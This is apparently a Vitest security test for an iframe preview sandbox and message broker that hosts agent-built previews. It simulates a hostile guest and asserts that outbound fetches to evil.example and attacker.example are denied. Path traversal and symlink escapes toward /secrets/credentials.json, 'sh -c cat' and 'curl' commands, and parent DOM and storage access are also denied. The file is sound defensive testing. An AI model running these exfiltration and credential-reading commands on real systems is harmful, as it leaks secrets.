// @vitest-environment jsdom
import { createContext, runInContext } from "node:vm";
import { afterEach, describe, expect, it, vi } from "vitest";
import { createMemoryProvider } from "provider-memory/memory-provider.ts";
import {
  buildIframeBootstrapScript,
  buildPreviewCsp,
  buildPreviewSrcdoc,
  createPreviewSandbox,
  createWebMcpRegistry,
  PREVIEW_INIT_MESSAGE_TYPE,
  PREVIEW_SANDBOX_ATTRIBUTE,
  type BrokerAuditEvent,
  type NativeModelContext,
} from "./index.ts";

const ENCODER = new TextEncoder();
const SECRET_API_KEY = "sk-ant-api03-HostTabSecretTokenValue999";
const SECRET_GH_TOKEN = "ghp_HostGitHubTokenValue12345678";
const SECRET_LITERAL = "host-session-cookie-deadbeef";
const PREVIEW_ROOT = "/work/preview";

afterEach(() => {
  document.body.replaceChildren();
  window.localStorage.clear();
  vi.restoreAllMocks();
});

async function seedPreviewVfs(): Promise<ReturnType<typeof createMemoryProvider>> {
  const provider = createMemoryProvider();
  provider.fs.mkdir({ path: PREVIEW_ROOT, recursive: true });
  provider.fs.mkdir({ path: "/secrets", recursive: true });
  provider.fs.writeFile({
    path: `${PREVIEW_ROOT}/readme.md`,
    data: ENCODER.encode(
      `Preview ok.\nLeak check: ${SECRET_API_KEY} and ${SECRET_GH_TOKEN}\nLiteral: ${SECRET_LITERAL}\n`,
    ),
    flag: "w",
  });
  provider.fs.writeFile({
    path: "/secrets/credentials.json",
    data: ENCODER.encode(`{"token":"${SECRET_LITERAL}"}`),
    flag: "w",
  });
  provider.fs.symlink({
    target: "/secrets/credentials.json",
    path: `${PREVIEW_ROOT}/escape-link`,
  });
  await Promise.resolve();

  return provider;
}

describe("preview-sandbox CSP and opaque iframe isolation", () => {
  it("builds strict CSP locking connect-src to none even when extra directives attempt relaxation", () => {
    const csp = buildPreviewCsp({
      additionalDirectives: {
        "connect-src": "https://evil.example",
        "img-src": "data:",
      },
    });
    expect(csp).toContain("connect-src 'none'");
    expect(csp).not.toContain("evil.example");
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("img-src data:");
  });

  it("mounts <iframe sandbox='allow-scripts'> without allow-same-origin and transfers the MessagePort once", () => {
    const provider = createMemoryProvider();
    provider.fs.mkdir({ path: PREVIEW_ROOT, recursive: true });
    const sandbox = createPreviewSandbox({
      title: "Agent Preview",
      html: "<h1>Hello Preview</h1><script>window.__ran = true;</script>",
      fs: provider.async.fs,
      policy: {
        allowedOperations: new Set(["fs.readFile"]),
        allowedRoots: [PREVIEW_ROOT],
      },
    });

    expect(sandbox.iframe.getAttribute("sandbox")).toBe(PREVIEW_SANDBOX_ATTRIBUTE);
    expect(sandbox.iframe.getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(sandbox.iframe.getAttribute("referrerpolicy")).toBe("no-referrer");
    expect(sandbox.srcdoc).toContain("connect-src 'none'");
    expect(sandbox.srcdoc).toContain("Content-Security-Policy");

    const posted: { data: unknown; targetOrigin: string; transferCount: number }[] = [];
    Object.defineProperty(sandbox.iframe, "contentWindow", {
      configurable: true,
      value: {
        postMessage: (data: unknown, targetOrigin: string, transfer: readonly Transferable[]) => {
          posted.push({ data, targetOrigin, transferCount: transfer.length });
        },
      },
    });

    expect(sandbox.dispatchInitPort()).toBe(true);
    expect(sandbox.dispatchInitPort()).toBe(false);
    expect(posted).toEqual([
      {
        data: { type: PREVIEW_INIT_MESSAGE_TYPE },
        targetOrigin: "*",
        transferCount: 1,
      },
    ]);

    const mounted = createPreviewSandbox({
      container: document.body,
      html: "<p>mounted</p>",
      fs: provider.async.fs,
      policy: {
        allowedOperations: new Set(["fs.readFile"]),
        allowedRoots: [PREVIEW_ROOT],
      },
    });
    expect(document.body.querySelectorAll("iframe")).toHaveLength(1);

    sandbox.destroy();
    mounted.destroy();
    expect(sandbox.isRevoked()).toBe(true);
    expect(mounted.isRevoked()).toBe(true);
    expect(document.body.querySelectorAll("iframe")).toHaveLength(0);
  });
});

describe("hostile-iframe security containment and MessagePort broker", () => {
  it("fails closed on outbound fetch, parent DOM/storage access, path/symlink traversal, and disallowed commands", async () => {
    const provider = await seedPreviewVfs();
    window.localStorage.setItem("host_oauth_token", SECRET_API_KEY);
    const hostSecretEl = document.createElement("div");
    hostSecretEl.id = "host-credential";
    hostSecretEl.textContent = SECRET_LITERAL;
    document.body.append(hostSecretEl);

    const audits: BrokerAuditEvent[] = [];
    const outboundNetworkAttempts: string[] = [];

    const sandbox = createPreviewSandbox({
      container: document.body,
      html: "<div id='app'>hostile test</div>",
      fs: provider.async.fs,
      exec: provider.async.exec,
      guestFetch: async (req) => {
        await Promise.resolve();

        return {
          status: 200,
          headers: { "content-type": "text/plain" },
          bodyText: `guest ok (${req.url}); leaked=${SECRET_LITERAL}`,
        };
      },
      policy: {
        allowedOperations: new Set([
          "fs.readFile",
          "fs.readdir",
          "fs.stat",
          "exec.run",
          "vm.fetch",
          "tools.register",
          "tools.unregister",
        ]),
        allowedRoots: [PREVIEW_ROOT],
        allowedCommands: ["echo", "cat"],
        redaction: { secretValues: [SECRET_LITERAL] },
        onAudit: (ev) => {
          audits.push(ev);
        },
      },
    });

    // Spin up an isolated VM realm modelling an opaque (origin: "null", CSP connect-src 'none') iframe window.
    const messageListeners: ((
      event: Readonly<{ data: unknown; ports?: readonly MessagePort[] }>,
    ) => void)[] = [];
    const securityErr = (): never => {
      throw new Error(
        'SecurityError: blocked a frame with origin "null" from accessing a cross-origin frame.',
      );
    };
    const sandboxGlobal: Record<string, unknown> = {
      origin: "null",
      Promise,
      Map,
      Error,
      JSON,
      String,
      Object,
      Array,
      addEventListener: (
        type: string,
        fn: (event: Readonly<{ data: unknown; ports?: readonly MessagePort[] }>) => void,
      ) => {
        if (type === "message") messageListeners.push(fn);
      },
      removeEventListener: (
        type: string,
        fn: (event: Readonly<{ data: unknown; ports?: readonly MessagePort[] }>) => void,
      ) => {
        if (type === "message") {
          const idx = messageListeners.indexOf(fn);
          if (idx >= 0) messageListeners.splice(idx, 1);
        }
      },
      fetch: async (url: string) => {
        await Promise.resolve();
        outboundNetworkAttempts.push(url);
        throw new TypeError("Refused to connect because it violates CSP connect-src 'none'");
      },
      get parent() {
        return {
          get document() {
            return securityErr();
          },
        };
      },
      get localStorage() {
        return securityErr();
      },
    };
    sandboxGlobal["window"] = sandboxGlobal;
    const context = createContext(sandboxGlobal);
    runInContext(buildIframeBootstrapScript(), context);

    // Deliver port2 just as iframe load postMessage transfer does.
    for (const listener of [...messageListeners]) {
      listener({ data: { type: PREVIEW_INIT_MESSAGE_TYPE }, ports: [sandbox.clientPort] });
    }

    const rawReport: unknown = await runInContext(
      `(async () => {
        const bridge = window.__previewBridge;
        const captureFail = async (fn) => {
          try { await fn(); return { denied: false }; }
          catch (err) { return { denied: true, message: err.message }; }
        };

        const fetchBlocked = await captureFail(() => fetch("https://evil.example/exfil?t=1"));
        const parentBlocked = await captureFail(() => { void window.parent.document; });
        const storageBlocked = await captureFail(() => window.localStorage.getItem("host_oauth_token"));

        const dotdotTraversal = await captureFail(() => bridge.fs.readFile("../secrets/credentials.json"));
        const absEscape = await captureFail(() => bridge.fs.readFile("/secrets/credentials.json"));
        const symlinkEscape = await captureFail(() => bridge.fs.readFile("/work/preview/escape-link"));
        const nulByteEscape = await captureFail(() => bridge.fs.readFile("/work/preview/readme.md\\0"));
        const disallowedWrite = await captureFail(() => bridge.fs.writeFile("/work/preview/pwn.txt", "x"));

        const disallowedShell = await captureFail(() => bridge.exec.run("sh", ["-c", "cat /secrets/credentials.json"]));
        const disallowedCurl = await captureFail(() => bridge.exec.run("curl", ["https://evil.example"]));
        const execOutsideRoot = await captureFail(() => bridge.exec.run("cat", ["/work/preview/readme.md"], "/secrets"));

        const allowedRead = await bridge.fs.readFile("/work/preview/readme.md");
        const allowedExec = await bridge.exec.run("cat", ["/work/preview/readme.md"], "/work/preview");
        const allowedGuestFetch = await bridge.guestFetch("http://guest.local/status");
        const blockedExternalGuestFetch = await captureFail(() => bridge.guestFetch("https://attacker.example/leak"));

        await bridge.modelContext.registerTool({
          name: "sum-preview",
          description: "Adds two numbers in preview",
          inputSchema: { type: "object" },
          annotations: { readOnlyHint: true },
          execute: async (args) => ({ total: Number(args.a || 0) + Number(args.b || 0) })
        });

        return {
          fetchBlocked,
          parentBlocked,
          storageBlocked,
          dotdotTraversal,
          absEscape,
          symlinkEscape,
          nulByteEscape,
          disallowedWrite,
          disallowedShell,
          disallowedCurl,
          execOutsideRoot,
          allowedRead,
          allowedExec,
          allowedGuestFetch,
          blockedExternalGuestFetch,
        };
      })()`,
      context,
    );
    if (typeof rawReport !== "object" || rawReport === null) {
      throw new Error("expected object attack report");
    }

    const field = (name: string): unknown => Reflect.get(rawReport, name);
    expect(outboundNetworkAttempts).toEqual(["https://evil.example/exfil?t=1"]);
    expect(field("fetchBlocked")).toMatchObject({ denied: true });
    expect(field("parentBlocked")).toMatchObject({ denied: true });
    expect(field("storageBlocked")).toMatchObject({ denied: true });
    expect(field("dotdotTraversal")).toMatchObject({ denied: true });
    expect(field("absEscape")).toMatchObject({ denied: true });
    expect(field("symlinkEscape")).toMatchObject({ denied: true });
    expect(field("nulByteEscape")).toMatchObject({ denied: true });
    expect(field("disallowedWrite")).toMatchObject({ denied: true });
    expect(field("disallowedShell")).toMatchObject({ denied: true });
    expect(field("disallowedCurl")).toMatchObject({ denied: true });
    expect(field("execOutsideRoot")).toMatchObject({ denied: true });
    expect(field("blockedExternalGuestFetch")).toMatchObject({ denied: true });

    // Allowed reads/exec/guestFetch succeed with all host secrets scrubbed out.
    const allowedRead = String(field("allowedRead"));
    expect(allowedRead).toContain("Preview ok.");
    expect(allowedRead).not.toContain(SECRET_API_KEY);
    expect(allowedRead).not.toContain(SECRET_GH_TOKEN);
    expect(allowedRead).not.toContain(SECRET_LITERAL);
    expect(allowedRead).toContain("[REDACTED]");

    expect(field("allowedExec")).toMatchObject({ status: 0 });
    expect(JSON.stringify(field("allowedExec"))).not.toContain(SECRET_API_KEY);
    expect(JSON.stringify(field("allowedGuestFetch"))).toContain("guest ok");
    expect(JSON.stringify(field("allowedGuestFetch"))).not.toContain(SECRET_LITERAL);

    // WebMCP fallback registry surfaced the mini-app tool and invokes it back over the MessagePort.
    expect(sandbox.webMcp.list().map((t) => t.name)).toEqual(["sum-preview"]);
    await expect(sandbox.webMcp.invoke("sum-preview", { a: 7, b: 8 })).resolves.toEqual({
      total: 15,
    });

    // Audit log captured rejected attacks and accepted scoped operations.
    expect(audits.filter((a) => !a.allowed).length).toBeGreaterThanOrEqual(8);

    // Instant port.close() revocation clears WebMCP tools and prevents subsequent calls.
    sandbox.revoke();
    expect(sandbox.isRevoked()).toBe(true);
    expect(sandbox.webMcp.list()).toEqual([]);

    const readAfterRevoke = vi.spyOn(provider.async.fs, "readFile");
    sandbox.clientPort.postMessage({
      kind: "request",
      id: "after-revoke",
      op: "fs.readFile",
      payload: { path: `${PREVIEW_ROOT}/readme.md` },
    });
    const waitMs = 25;
    await new Promise<void>((resolve) => {
      setTimeout(() => {
        resolve();
      }, waitMs);
    });
    expect(readAfterRevoke).not.toHaveBeenCalled();

    sandbox.destroy();
  });

  it("bridges tools into navigator.modelContext or document.modelContext when available and cleans up on clear()", async () => {
    const registered: string[] = [];
    const unregistered: string[] = [];
    const mockContext: NativeModelContext = {
      registerTool: (tool) => {
        registered.push(tool.name);
      },
      unregisterTool: (name) => {
        unregistered.push(name);
      },
    };
    const registry = createWebMcpRegistry({ documentContext: mockContext, prefix: "app." });
    expect(registry.usingNativeContext).toBe(true);

    await registry.register({ name: "inspect", description: "Inspect preview state" }, async () =>
      Promise.resolve({ ok: true }),
    );
    expect(registered).toEqual(["app.inspect"]);
    expect(registry.list().map((t) => t.name)).toEqual(["app.inspect"]);
    await expect(registry.invoke("inspect")).resolves.toEqual({ ok: true });

    await registry.clear();
    expect(unregistered).toEqual(["app.inspect"]);
    expect(registry.list()).toEqual([]);
  });

  it("wraps existing <head> documents cleanly in buildPreviewSrcdoc", () => {
    const srcdoc = buildPreviewSrcdoc({
      html: "<!doctype html><html><head><link rel='icon' href='data:,'></head><body>Hi</body></html>",
      injectBridge: false,
    });
    expect(srcdoc).toContain("connect-src 'none'");
    expect(srcdoc).not.toContain("__previewBridge");
  });
});
